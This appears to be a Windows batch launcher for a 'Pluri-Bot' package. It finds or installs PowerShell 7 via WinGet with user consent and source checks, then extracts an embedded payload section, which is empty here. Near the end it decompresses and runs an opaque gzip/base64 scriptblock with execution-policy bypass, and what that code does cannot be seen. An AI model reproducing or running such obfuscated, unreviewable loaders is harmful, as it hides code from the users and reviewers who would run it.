@echo off
setlocal EnableExtensions DisableDelayedExpansion
set "ERRORLEVEL="
set "PLURI_BOT_SELF=%~f0"
set "PLURI_BOT_INPUT_COUNT=0"
:pluri_bot_collect_arguments
set "PLURI_BOT_INPUT=%~1"
if defined PLURI_BOT_INPUT goto pluri_bot_capture_argument
rem Only absent or empty-quoted input reaches this line; never expand task text here.
if "%1"=="" goto pluri_bot_arguments_ready
:pluri_bot_capture_argument
set /a PLURI_BOT_INPUT_COUNT+=1 >nul
set "PLURI_BOT_INPUT_%PLURI_BOT_INPUT_COUNT%=%~1"
shift
goto pluri_bot_collect_arguments
:pluri_bot_arguments_ready
rem PLURI_BOT_ENGINE_VERSION=5
rem The next block holds no label and nothing jumps over it, because cmd can miss a label far ahead in a copy with bare LF line endings.
rem Its last line is indented, because every engine takes the first line that holds only a closing parenthesis as the end of the batch block.
set "PLURI_BOT_REASON="
rem These searches cover only the folders on PATH, never the current folder, so a file beside the package cannot pose as either program.
rem They stay outside delayed expansion, which would drop an exclamation mark from a path in a loop variable.
for %%P in (pwsh.exe) do set "PLURI_BOT_PWSH=%%~$PATH:P"
if not defined PLURI_BOT_PWSH (
    for %%W in (winget.exe) do set "PLURI_BOT_WINGET=%%~$PATH:W"
    setlocal EnableDelayedExpansion
    set "PLURI_BOT_CAN_ASK="
    set "PLURI_BOT_POWERSHELL_DIR="
    set "PLURI_BOT_PENDING="
    rem Which folder ProgramFiles names on a 64-bit Windows depends on the console, so use the names of the 64-bit and the 32-bit folder that
    rem hold in every console. A 32-bit Windows has only ProgramFiles. The quotes keep the parenthesis in the name from ending this block.
    set "PLURI_BOT_NATIVE_PROGRAMS=!ProgramFiles!"
    if defined ProgramW6432 set "PLURI_BOT_NATIVE_PROGRAMS=!ProgramW6432!"
    set "PLURI_BOT_X86_PROGRAMS=!ProgramFiles!"
    if not "!ProgramFiles(x86)!"=="" set "PLURI_BOT_X86_PROGRAMS=!ProgramFiles(x86)!"
    rem A console keeps the PATH it started with, so look where WinGet and the older MSI installer put pwsh.exe.
    if exist "!LOCALAPPDATA!\Microsoft\WindowsApps\pwsh.exe" (
        set "PLURI_BOT_POWERSHELL_DIR=!LOCALAPPDATA!\Microsoft\WindowsApps"
    ) else if exist "!PLURI_BOT_NATIVE_PROGRAMS!\PowerShell\7\pwsh.exe" (
        set "PLURI_BOT_POWERSHELL_DIR=!PLURI_BOT_NATIVE_PROGRAMS!\PowerShell\7"
    ) else if exist "!PLURI_BOT_X86_PROGRAMS!\PowerShell\7\pwsh.exe" set "PLURI_BOT_POWERSHELL_DIR=!PLURI_BOT_X86_PROGRAMS!\PowerShell\7"
    if not defined PLURI_BOT_POWERSHELL_DIR (
        if not defined PLURI_BOT_WINGET if exist "!LOCALAPPDATA!\Microsoft\WindowsApps\winget.exe" set "PLURI_BOT_WINGET=!LOCALAPPDATA!\Microsoft\WindowsApps\winget.exe"
        rem timeout refuses redirected input, so it tells whether a person can answer. Internal modes and a payload dump never ask or pause.
        "!SystemRoot!\System32\timeout.exe" /t 0 /nobreak >nul 2>nul
        if not errorlevel 1 set "PLURI_BOT_CAN_ASK=1"
        rem The mode is the first argument after any --host and --model with their values, as in the payload.
        set "PLURI_BOT_MODE="
        set "PLURI_BOT_VALUE="
        for /l %%I in (1,1,!PLURI_BOT_INPUT_COUNT!) do if not defined PLURI_BOT_MODE (
            set "PLURI_BOT_TOKEN=!PLURI_BOT_INPUT_%%I!"
            set "PLURI_BOT_KIND=mode"
            if defined PLURI_BOT_VALUE if not "!PLURI_BOT_TOKEN:~0,1!"=="-" set "PLURI_BOT_KIND=value"
            if "!PLURI_BOT_TOKEN!"=="--host" set "PLURI_BOT_KIND=option"
            if "!PLURI_BOT_TOKEN!"=="--model" set "PLURI_BOT_KIND=option"
            set "PLURI_BOT_VALUE="
            if "!PLURI_BOT_KIND!"=="option" set "PLURI_BOT_VALUE=1"
            if "!PLURI_BOT_KIND!"=="mode" set "PLURI_BOT_MODE=!PLURI_BOT_TOKEN!."
        )
        if "!PLURI_BOT_MODE:~0,11!"=="--internal-" set "PLURI_BOT_CAN_ASK="
        if "!PLURI_BOT_MODE!"=="--dump-payload." set "PLURI_BOT_CAN_ASK="
        >&2 echo This package runs in PowerShell 7, which was not found on this computer. Windows includes only an older version.
        if not defined LOCALAPPDATA (
            set "PLURI_BOT_REASON=LOCALAPPDATA is not set here, so an installation could not be recorded. Nothing was installed."
        ) else if not defined PLURI_BOT_WINGET (
            set "PLURI_BOT_REASON=WinGet, which could install it, was not found either."
        ) else if not defined PLURI_BOT_CAN_ASK (
            set "PLURI_BOT_REASON=Nobody can answer here, so nothing was installed."
        ) else (
            rem The question goes to the console itself, so that a person sees it also when the output goes to a file.
            >con echo WinGet can install PowerShell 7 from Microsoft now. If you answer yes, you also accept the terms of WinGet's source and of PowerShell.
            set "PLURI_BOT_ANSWER="
            >con set /p "PLURI_BOT_ANSWER=Install PowerShell 7? Type yes or no: "
            if /i not "!PLURI_BOT_ANSWER!"=="yes" if /i not "!PLURI_BOT_ANSWER!"=="y" set "PLURI_BOT_REASON=Nothing was installed."
        )
        if not defined PLURI_BOT_REASON (
            rem A policy or a user can give another source the name winget, so the address has to be the one that Microsoft uses.
            "!PLURI_BOT_WINGET!" source export --name winget 2>nul | "!SystemRoot!\System32\findstr.exe" /l /c:"\"Arg\":\"https://cdn.winget.microsoft.com/cache\"" >nul
            if errorlevel 1 set "PLURI_BOT_REASON=WinGet did not confirm that its source named winget belongs to Microsoft. Nothing was installed."
        )
        if not defined PLURI_BOT_REASON (
            rem WinGet would upgrade a PowerShell that is installed but was not found, and the record below would then claim it. So only
            rem the code for "no package found" goes on. WinGet fails with negative codes, which "if errorlevel 1" does not see.
            "!PLURI_BOT_WINGET!" list --id Microsoft.PowerShell --exact --source winget --accept-source-agreements >nul 2>nul
            set "PLURI_BOT_NATIVE=!ERRORLEVEL!"
            if "!PLURI_BOT_NATIVE!"=="0" (
                set "PLURI_BOT_REASON=PowerShell is already installed, but its pwsh.exe was not found. Turn on its app execution alias in the Windows settings, or repair the installation. Nothing was installed."
            ) else if not "!PLURI_BOT_NATIVE!"=="-1978335212" (
                set "PLURI_BOT_REASON=WinGet could not check whether PowerShell is already installed. It ended with code !PLURI_BOT_NATIVE!. Nothing was installed."
            )
        )
        if not defined PLURI_BOT_REASON (
            rem The record is prepared first, so that a store that takes no record stops the launch before it installs anything. mkdir fails
            rem for a folder that exists, so each launch prepares its record in a folder that no other launch writes to or deletes.
            set "PLURI_BOT_RECORD=!LOCALAPPDATA!\Pluri-Bot\engine\installed-powershell.json"
            if not exist "!LOCALAPPDATA!\Pluri-Bot\engine\" mkdir "!LOCALAPPDATA!\Pluri-Bot\engine" 2>nul
            for /l %%N in (1,1,50) do if not defined PLURI_BOT_PENDING mkdir "!LOCALAPPDATA!\Pluri-Bot\engine\installed-powershell.%%N.tmp" 2>nul && set "PLURI_BOT_PENDING=!LOCALAPPDATA!\Pluri-Bot\engine\installed-powershell.%%N.tmp"
            set "PLURI_BOT_REASON=The installation could not be recorded in !PLURI_BOT_RECORD!, so nothing was installed."
            rem A console started with cmd /u would write UTF-16 here, so a cmd of its own writes the line.
            if defined PLURI_BOT_PENDING (>"!PLURI_BOT_PENDING!\record.json" "!SystemRoot!\System32\cmd.exe" /d /a /c echo {"schema":1,"package":"Microsoft.PowerShell","source":"winget"}) 2>nul && set "PLURI_BOT_REASON="
        )
        if not defined PLURI_BOT_REASON (
            rem Every WinGet call looks the source up by name again, so check it once more right before the installation.
            "!PLURI_BOT_WINGET!" source export --name winget 2>nul | "!SystemRoot!\System32\findstr.exe" /l /c:"\"Arg\":\"https://cdn.winget.microsoft.com/cache\"" >nul
            if errorlevel 1 set "PLURI_BOT_REASON=WinGet did not confirm that its source named winget belongs to Microsoft. Nothing was installed."
        )
        if not defined PLURI_BOT_REASON (
            "!PLURI_BOT_WINGET!" install --id Microsoft.PowerShell --exact --source winget --no-upgrade --accept-source-agreements --accept-package-agreements
            set "PLURI_BOT_NATIVE=!ERRORLEVEL!"
            if not "!PLURI_BOT_NATIVE!"=="0" set "PLURI_BOT_REASON=WinGet could not install PowerShell 7. It ended with code !PLURI_BOT_NATIVE!."
        )
        if not defined PLURI_BOT_REASON (
            rem The wrapper leaves the record and not the payload, so that a launch that stops later still leaves it for a clean-up.
            move /y "!PLURI_BOT_PENDING!\record.json" "!PLURI_BOT_RECORD!" >nul 2>nul || >&2 echo PowerShell 7 was installed, but this could not be recorded in "!PLURI_BOT_RECORD!".
            if exist "!LOCALAPPDATA!\Microsoft\WindowsApps\pwsh.exe" (
                set "PLURI_BOT_POWERSHELL_DIR=!LOCALAPPDATA!\Microsoft\WindowsApps"
            ) else if exist "!PLURI_BOT_NATIVE_PROGRAMS!\PowerShell\7\pwsh.exe" (
                set "PLURI_BOT_POWERSHELL_DIR=!PLURI_BOT_NATIVE_PROGRAMS!\PowerShell\7"
            ) else if exist "!PLURI_BOT_X86_PROGRAMS!\PowerShell\7\pwsh.exe" set "PLURI_BOT_POWERSHELL_DIR=!PLURI_BOT_X86_PROGRAMS!\PowerShell\7"
            if not defined PLURI_BOT_POWERSHELL_DIR set "PLURI_BOT_REASON=PowerShell 7 was installed, but this window cannot find it. Start this package again in a new window."
        )
        if defined PLURI_BOT_PENDING (
            del "!PLURI_BOT_PENDING!\record.json" 2>nul
            rmdir "!PLURI_BOT_PENDING!" 2>nul
        )
        if defined PLURI_BOT_REASON (
            >&2 echo !PLURI_BOT_REASON!
            >&2 echo Microsoft describes how to install PowerShell 7 here:
            >&2 echo   https://learn.microsoft.com/powershell/scripting/install/install-powershell-on-windows
            if defined PLURI_BOT_CAN_ASK >con pause
        )
    )
    rem The loop carries the path that was found out of this setlocal unchanged, whatever characters it holds. PATH stays as it is, because
    rem PowerShell 7 puts its own folder on the PATH of its process when it starts.
    if not defined PLURI_BOT_REASON for /f "eol=| delims=" %%P in ("!PLURI_BOT_POWERSHELL_DIR!") do endlocal & set "PLURI_BOT_PWSH=%%P\pwsh.exe"
    )
rem cmd can lose the code of an exit inside nested blocks, so the refusal ends here.
if defined PLURI_BOT_REASON exit /b 1
set "PLURI_BOT_NONCE="
rem The outer quotes keep cmd from taking the quotes off the path. The doubled percent signs let that
rem cmd put the path in, so that it is not parsed for further variables or carets.
for /f %%I in ('^""%%PLURI_BOT_PWSH%%" -NoProfile -Command "[Guid]::NewGuid().ToString('N')"^"') do set "PLURI_BOT_NONCE=%%I"
if not defined PLURI_BOT_NONCE exit /b 1
set "PLURI_BOT_TMP_PS1=%TEMP%\pluri-bot-updater-%PLURI_BOT_NONCE%.ps1"
set "PLURI_BOT_RECEIPT=%PLURI_BOT_TMP_PS1%.exit"
"%PLURI_BOT_PWSH%" -NoProfile -ExecutionPolicy Bypass -EncodedCommand JABFAHIAcgBvAHIAQQBjAHQAaQBvAG4AUAByAGUAZgBlAHIAZQBuAGMAZQAgAD0AIAAnAFMAdABvAHAAJwANAAoAdAByAHkAIAB7AA0ACgAgACAAIAAgAGkAZgAgACgAVABlAHMAdAAtAFAAYQB0AGgAIAAtAEwAaQB0AGUAcgBhAGwAUABhAHQAaAAgACQAZQBuAHYAOgBQAEwAVQBSAEkAXwBCAE8AVABfAFIARQBDAEUASQBQAFQAKQAgAHsAIAB0AGgAcgBvAHcAIAAnAEMAbwBtAHAAbABlAHQAaQBvAG4AIAByAGUAYwBlAGkAcAB0ACAAcABhAHQAaAAgAGEAbAByAGUAYQBkAHkAIABlAHgAaQBzAHQAcwAuACcAIAB9AA0ACgAgACAAIAAgACQAYgB5AHQAZQBzACAAPQAgAFsASQBPAC4ARgBpAGwAZQBdADoAOgBSAGUAYQBkAEEAbABsAEIAeQB0AGUAcwAoACQAZQBuAHYAOgBQAEwAVQBSAEkAXwBCAE8AVABfAFMARQBMAEYAKQANAAoAIAAgACAAIAAkAHQAZQB4AHQAIAA9ACAAWwBUAGUAeAB0AC4AVQBUAEYAOABFAG4AYwBvAGQAaQBuAGcAXQA6ADoAbgBlAHcAKAAkAGYAYQBsAHMAZQAsACAAJAB0AHIAdQBlACkALgBHAGUAdABTAHQAcgBpAG4AZwAoACQAYgB5AHQAZQBzACkADQAKACAAIAAgACAAJABiAGUAZwBpAG4AIAA9ACAAJwAjACMAIwAgAD0APQA9ACAAUABPAFcARQBSAFMASABFAEwATABfAFAAQQBZAEwATwBBAEQAXwAnACAAKwAgACcAQgBFAEcASQBOACAAPQA9AD0AJwANAAoAIAAgACAAIAAkAGUAbgBkACAAPQAgACcAIwAjACMAIAA9AD0APQAgAFAATwBXAEUAUgBTAEgARQBMAEwAXwBQAEEAWQBMAE8AQQBEAF8AJwAgACsAIAAnAEUATgBEACAAPQA9AD0AJwANAAoAIAAgACAAIAAkAHMAdABhAHIAdAAgAD0AIAAkAHQAZQB4AHQALgBJAG4AZABlAHgATwBmACgAJABiAGUAZwBpAG4ALAAgAFsAUwB0AHIAaQBuAGcAQwBvAG0AcABhAHIAaQBzAG8AbgBdADoAOgBPAHIAZABpAG4AYQBsACkADQAKACAAIAAgACAAJABzAHQAbwBwACAAPQAgACQAdABlAHgAdAAuAEwAYQBzAHQASQBuAGQAZQB4AE8AZgAoACQAZQBuAGQALAAgAFsAUwB0AHIAaQBuAGcAQwBvAG0AcABhAHIAaQBzAG8AbgBdADoAOgBPAHIAZABpAG4AYQBsACkADQAKACAAIAAgACAAaQBmACAAKAAkAHMAdABhAHIAdAAgAC0AbAB0ACAAMAAgAC0AbwByACAAJABzAHQAbwBwACAALQBsAGUAIAAkAHMAdABhAHIAdAApACAAewAgAHQAaAByAG8AdwAgACcARQBtAGIAZQBkAGQAZQBkACAAcABhAHkAbABvAGEAZAAgAG0AYQByAGsAZQByAHMAIABhAHIAZQAgAGkAbgB2AGEAbABpAGQALgAnACAAfQANAAoAIAAgACAAIAAkAHAAYQB5AGwAbwBhAGQAIAA9ACAAJAB0AGUAeAB0AC4AUwB1AGIAcwB0AHIAaQBuAGcAKAAkAHMAdABhAHIAdAAgACsAIAAkAGIAZQBnAGkAbgAuAEwAZQBuAGcAdABoACwAIAAkAHMAdABvAHAAIAAtACAAJABzAHQAYQByAHQAIAAtACAAJABiAGUAZwBpAG4ALgBMAGUAbgBnAHQAaAApAC4AVAByAGkAbQAoAFsAYwBoAGEAcgBdADEAMwAsACAAWwBjAGgAYQByAF0AMQAwACkADQAKACAAIAAgACAAJABzAHQAcgBlAGEAbQAgAD0AIABbAEkATwAuAEYAaQBsAGUAUwB0AHIAZQBhAG0AXQA6ADoAbgBlAHcAKAAkAGUAbgB2ADoAUABMAFUAUgBJAF8AQgBPAFQAXwBUAE0AUABfAFAAUwAxACwAIABbAEkATwAuAEYAaQBsAGUATQBvAGQAZQBdADoAOgBDAHIAZQBhAHQAZQBOAGUAdwAsACAAWwBJAE8ALgBGAGkAbABlAEEAYwBjAGUAcwBzAF0AOgA6AFcAcgBpAHQAZQAsACAAWwBJAE8ALgBGAGkAbABlAFMAaABhAHIAZQBdADoAOgBOAG8AbgBlACkADQAKACAAIAAgACAAdAByAHkAIAB7ACAAJABkAGEAdABhACAAPQAgAFsAVABlAHgAdAAuAFUAVABGADgARQBuAGMAbwBkAGkAbgBnAF0AOgA6AG4AZQB3ACgAJABmAGEAbABzAGUALAAgACQAdAByAHUAZQApAC4ARwBlAHQAQgB5AHQAZQBzACgAJABwAGEAeQBsAG8AYQBkACAAKwAgAFsAYwBoAGEAcgBdADEAMwAgACsAIABbAGMAaABhAHIAXQAxADAAKQA7ACAAJABzAHQAcgBlAGEAbQAuAFcAcgBpAHQAZQAoACQAZABhAHQAYQApADsAIAAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAJAB0AHIAdQBlACkAIAB9ACAAZgBpAG4AYQBsAGwAeQAgAHsAIAAkAHMAdAByAGUAYQBtAC4ARABpAHMAcABvAHMAZQAoACkAIAB9AA0ACgAgACAAIAAgAGUAeABpAHQAIAAwAA0ACgB9AA0ACgBjAGEAdABjAGgAIAB7ACAAWwBDAG8AbgBzAG8AbABlAF0AOgA6AEUAcgByAG8AcgAuAFcAcgBpAHQAZQBMAGkAbgBlACgAJABfAC4ARQB4AGMAZQBwAHQAaQBvAG4ALgBNAGUAcwBzAGEAZwBlACkAOwAgAGUAeABpAHQAIAAxACAAfQA=
if errorlevel 1 exit /b 1
if not exist "%PLURI_BOT_TMP_PS1%" exit /b 1
setlocal EnableDelayedExpansion
(
    "!PLURI_BOT_PWSH!" -NoProfile -ExecutionPolicy Bypass -File "!PLURI_BOT_TMP_PS1!" -SelfPath "!PLURI_BOT_SELF!"
    set "PLURI_BOT_NATIVE=!ERRORLEVEL!"
    set "PLURI_BOT_RETURN=4"
    set "PLURI_BOT_VALID="
    set "PLURI_BOT_PACKET="
    if exist "!PLURI_BOT_RECEIPT!" (
        for %%R in ("!PLURI_BOT_RECEIPT!") do if %%~zR LEQ 128 set /p "PLURI_BOT_PACKET=" < "!PLURI_BOT_RECEIPT!"
    )
    if "!PLURI_BOT_PACKET!"=="!PLURI_BOT_NONCE! !PLURI_BOT_NATIVE!" (
        set "PLURI_BOT_RETURN=!PLURI_BOT_NATIVE!"
        set "PLURI_BOT_VALID=1"
    )
    if not defined PLURI_BOT_VALID (
        >&2 echo Pluri-Bot: PowerShell invocation failed; native exit code !PLURI_BOT_NATIVE!.
        >&2 echo Retained temporary payload: !PLURI_BOT_TMP_PS1!
        set "PLURI_BOT_RETURN=4"
    ) else (
        "!PLURI_BOT_PWSH!" -NoProfile -ExecutionPolicy Bypass -EncodedCommand JABiAHUAZgBmAGUAcgAgAD0AIABbAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtAF0AOgA6AG4AZQB3ACgAWwBDAG8AbgB2AGUAcgB0AF0AOgA6AEYAcgBvAG0AQgBhAHMAZQA2ADQAUwB0AHIAaQBuAGcAKAAnAEgANABzAEkAQQBBAEEAQQBBAEEAQQBBAEMAcwAxAFgAYgBXADgAYQBPAFIARAArAGoAcwBSAC8AbQBFAFMAbwBMAEMAcQBzAEMASwBuAHUAYwBsAFIASQBUAFEAaABwAFYAMABvAFQARgBCAEoAVgB1AGcAaABWAGoAbgBjAEkAVgBvAHkAOQBzAG0AZABUAGEASgB2AC8AWAB0AG0ANwBDAHcAdQBVAHQATAAyAGUAZABPAGMAUABZAGIAMwByAG0AWABuAG0AOABiAHgAbABrAGkAcABPAFEAaQB1AEkAbABDAEQAQgBwAFAAaQBNAHIAYQBGAE0AagBUAGoAUgBkAEMAWQBrAFgAagBBAFMAagB3AGgAZgBxAGgAVQBBAEEARABHAEIAbwBLAFoAUwBLAGEARwBsAEUASQBMADYAOQBzAGsANgB0AEoAaQBGAFcAMQBvAGsATwBHADQAMAA0AEEAcwBZAHAATgBRAG8AZQBNAG8AVQBIAE0AZAB4ADYAMwBxAFIASQBQAGkALwBwAHoAZwBSAHoAcQB4AFcAOABLAFoAZQByAGEAUgBXAHEASABzAFkATABTAHoAaAA3AFAAWAA2AE4AdQB6AHIAVwBhAEkAVgBLAG4AcQB2AFkANQBTAGIAWAA2AFAATAB6AFQAZABYAHEAUwBJAHgAdwB6AEIAUwBoAEUAWQBuAEkAegBTAFAAZwBxAE4AZABIAG4AcwB2AHUATgBGAFcAVAB5AGoAOABJAE4AUgBoAEoAeAB5AHgAQwBiADUAagBLAHAAYgArAFQATABXAFMAcABIAGQAUwBjAEwARABFAFMASABEAGcAawBsAGsATAAyADkANQBXAEsAegBrAHgAaQBSAEcAUABqAEIAQwA0AFYAcABZAGcARgBZAHIAZwBDAGwAbAA4AFQARwBUAEUAWABVAHAAbwBvAFEAZgB0ACsAVgBIADcAOQBjADcAagBsAHcAbQBxAHcAVgB4AFkAYwB1AGgANgBjAFAAagA4AHkAUwB0AE0AbQBMAEUANAAxAE8ANgBGAFUAOQAxAHUAZAA5AHAAdQA3AFIAWQA3AFkAZgB3AGgAVABVAFkANABZADQAbwBFAHoAdwBEAGwAUQBrADQAcQBrADcAcwA5AGwAVABLAGEASgBkAHAAUQBzAFAAKwBBAFIAcQBFADgANwBJAFMAeABsAFAAdABOADYARQArAFoARwBhAEcAegBsAGoAKwBGAE4AMABwAHcASABXAE0AVABSAGsAagBuAHoATgBMAEEARwBHADIAZwBCADIAUgBTAGIASQB6AFgAZwBlAFIARQA0AHAAegBRAEsASABCAHMATwB4AFkAegB4AHEARgB2AGsASgBGAC8AOABTAEcAdwBaAEIAdwBEAEMAYQBOAHAATQB3AFAATwBPAEUAZAByADgANAAyAGQATQBvAE4ATgBpAEIAUQBOAHkAWQBCAEYAbgBoAHAAQgBpAC8AeABqAEwARwB5AGkAcgBRACsAbwAvAE0AMQBFAHMAbgB1ADcAUABFADQANABTAHkAUQBqAGIAUAB5AE0AdgA3AC8AcwAxAEoAMwBXAEUAdAA2AGkARAA0ADkASQBUAGIAUwBaAE0AWQBmAGsAWgBKAEYANQBPAFoAZwBIAEcAMgA1AFAALwBVADgAVABIAE4AQQBIAG8AZQBJAGwAegByAHQAMABNAGsARgBUAGUAQwB3ACsAbAB3AEMAdgB4ADIAVgBPAFYAcQBSAHMAZwBwAHgAMgA2AGYAZgBBAFkAbQBHAFEAawB6AGEATABSAHEAWQBvAEQAMQB5ADMAMQBxAHgAQwBEADkANAB6AFkANgBkAE0AaABzAGQAUwBhAHYANwB1AHIAZABSADMAVABBAGEAZABWAHcANQBFAEkAVQBKAG0AcwBkAHEAVQBWAEIAVgBGAFkAdQA5AFoASABnAHAAZwBCADgAMgBsAHEANQAxAFgAagBSAHoAWQBEAHEAMwBlADYAdABUAG8AVAA2AEQAdwBFAC8AaQBrAEgAYwB3ADUASgBrADUAMQBVAEMAQgArAG0AOQAxAFoAOQB0AFYAZABYAE4AQQBvAG8AMwBiAHIAcQBXAEMAeQBXAEoANQBrAEsAZABTAEQAUwA0AGwAVQA4AFMAbgB5AEIANAB5AEQAdwBMADEAdgBGAEkAcABkAE0AawBlAEsARABqAHQAQgBBAGYAagBnAGoAeQAzAFYAbgBtAGQAaABUAHcAdQBtAFMAMQBRADYAKwBaAE0ARgA0AFYASwA4AGMAOQBDAEEAdgBSADQAVQArAFYAcgBtAHIAcQB4AGgAcgA3AGUANgBPAFAAagA2AEYAWQBLADkAMQBmAGIARgBpAHgAegAyAFgAZwA4AE8ARwB1ADcAcgBiAG0AdgB0AHoATgBxAHYAVQBCAHgAZAByAHYAagBkAHYAMQBFADQAZAB5AEcARwBNAFUAeQBFAFIASABEADEAdgBlAG4ATgBBADkAZQBwAG8AaQBaAG8AQQB3AG0AcQAyAEkAVgBqAGoAQgBLAGQAVwBMAGoALwBRAC8ASgAvAFAAbABiACsAVwBzAFgASwAwAFgAOABWAEsAZwA1AHQAcwBDAHMAawBHAHYAQQBDAEEAaABjAHoAegBwAGQAVgA0AFEALwBMAHAAZgBvADMAYgB5AEYAWABCAFkAbgBUAFoAWQBFAFoAQgBLAFUASgBFAGoAUQB6AFEAWQBUAHgAdgAwAHIANAB3AGQASAAvAEkAVAB2AHYARgBvAFMAMwBZAHgAQQB4AEsAaABMAGsAVQBzAG8AWgA4AEcAOAA3AHIAOABZAGIAMABvAFcAaAB2AGsANABXAHkAOQBnAHYAUgBKAHYAUQBYAG0AMwBDAGMAMQBUADMATgBGADMAVgAxAFcATABsADQAMABwAGYAcQAwAGMAMABGAEYANwByAGQAegBnAGYAKwBTAG8AYgBGAEwASgBsAHoAUABsAFkANAA5AFoARQBLAEMAYgBsADcAcgBKAFkAZwBEAHMAegBpAEUAVgBSAHoAUwBOAG4AVwArAEgAVAB6ADkAVAA3AEkAYQBQAHAAZQByAC8AOABVAGEAWABQAFIANgBUAHYAdABRAG4AWAAxADAAdAB0AE8ATgBPADMAUABzAE0AMAA0AGMAKwBpAFIAWQBWAC8AbwA5AEgATgB0AGEARwBsAHUAVAAyAFkAZgBOADAAYwBPAHQAYgBFAHkAMgA2ADcAcwBNAHgAdwBoAEoARwBOADEAQwBPAFQASQBtADcAcwBwAFAASgAzAEkAMgAwAHQAeQB2AEkAYgBMADMAcABvAEUAZgA0AHIARgBuAFAAQgBwADIAcgBsAHEAVgBxAHAAdgAvAEUALwAxAFUAcgBOADYAegAzADIAdwAvAFAAUQA0AEEAUQBOAEsAdQA1AFkAcgBJADkASQBKAC8AVgBxAHAAZQBhAGQAWQBLADUAawA5AHEAQQAyAFkAZABKAGkAdABVAEoAbQBVAFQAagB6ADcATQBDAGQASABhAGsASgB3AGgAbgAwADMARgBEAFIAaQB0AHgAagA2ADEAdwBRAEcAaQBiAGQAegBVAE0ATgAxAFcATgAzAGUASAA1AHoARgBYADAAOAB1AGIAegArAGUARABYAG8ARAA2AEwAaABOAGIAVABPAHQATwBGAFkAbQB0AGUAZABrAG4AQQA0AGkAbQB4AGYASwAyAEoAQwBvAFkARwBXAE4AcABuAHkAUABBACsAZwBkAFUAOQB3ADAARABuAHkASAAzAEsASgAwAHUAegBhAHUAbQBNAHEAaAB0AHYAbwBNAGwAeQB2AGIAZQBOAHUAZAA3ADIANgB1AGYAOABLADIAbQA3AHEAegAyADYAbwA3AHEAYgAyAHIAQgBlAEEAUQBZADQAaQBJAGQAOAA1AGcARQArAFoAdQBzAGMANAByAEIAZgB4AFgAaQBzAGwAKwBPADAAMgBIAGUATgB1AHQAeAB6AHoARwBjAEMAegBWAE0AbwBMAE4AcwBOAG0AegBtADQAZQBMADcAVgBsAHAAKwBwAHQAVQBuAFIAeABlAGQARQBmAHcARQB1AG8AUQB4ADEAZQBiAHYATgAzAGYAWABOADEAQQBTAC8AaABsAGsAKwBaAEcAUgA4AGMAcgBoADcAYgB1AFcAYgBHAEsAVwBYAFMAUQBiAHoARwBPAFkAVQAzADEAMgBkAEgAQQA4AFcAMQBhADMAcgBqAGIAbABmAGgAcAB5AEIARAAwAG8AUwBhAEgAeABkAGQASABPAGIARgBvAHkARABQAFUAOABiAGkAWQB5AGwAZABnADcAWQBiAHIAaABSAFYAMQB0ADkAYgBiAHEAMwBGAEYAYQA2AGMAZQBwADcAYwBMAFYANgBkAG8AbgAvAE0AWgAyADUANgBXAGYAZQBlAE4AYgAyADgAdwBPADIANwBYAFUAcwBFAFIAMAB3ACsAZQA2ADgAbwBPAFgAVQBUAEEAMgA2AFMANABUAE8ATgBNACsATABUAEkAbQBkAHUAKwAxAHAAWgA3AFUAVgA4ACsAbwBVAGYAagBDAEEAOABGAHcAcQBEACsAaABYADYANABJADYAQgBiADQASAByAGYAdgArACsAZgBiADYAVQBHAEcAKwA1AFoAcgBwAEMANgAvAHoARgB1AFMARABvADUATABuAHYATgArADEAdgAyADMASABVAHUAVABJAFAAQQBBAEEAPQAnACkAKQA7ACAAJABnAHoAaQBwACAAPQAgAFsASQBPAC4AQwBvAG0AcAByAGUAcwBzAGkAbwBuAC4ARwBaAGkAcABTAHQAcgBlAGEAbQBdADoAOgBuAGUAdwAoACQAYgB1AGYAZgBlAHIALAAgAFsASQBPAC4AQwBvAG0AcAByAGUAcwBzAGkAbwBuAC4AQwBvAG0AcAByAGUAcwBzAGkAbwBuAE0AbwBkAGUAXQA6ADoARABlAGMAbwBtAHAAcgBlAHMAcwApADsAIAAkAHIAZQBhAGQAZQByACAAPQAgAFsASQBPAC4AUwB0AHIAZQBhAG0AUgBlAGEAZABlAHIAXQA6ADoAbgBlAHcAKAAkAGcAegBpAHAAKQA7ACAAJgAgACgAWwBzAGMAcgBpAHAAdABiAGwAbwBjAGsAXQA6ADoAQwByAGUAYQB0AGUAKAAkAHIAZQBhAGQAZQByAC4AUgBlAGEAZABUAG8ARQBuAGQAKAApACkAKQA=
        if not "!ERRORLEVEL!"=="0" set "PLURI_BOT_RETURN=4"
    )
    exit /b !PLURI_BOT_RETURN!
)
### === DLSS5_SECTION_MISSION_BEGIN ===
### === DLSS5_SECTION_MISSION_END ===
### === DLSS5_SECTION_STATE_BEGIN ===
### === DLSS5_SECTION_STATE_END ===
### === POWERSHELL_PAYLOAD_BEGIN ===
### === POWERSHELL_PAYLOAD_END ===
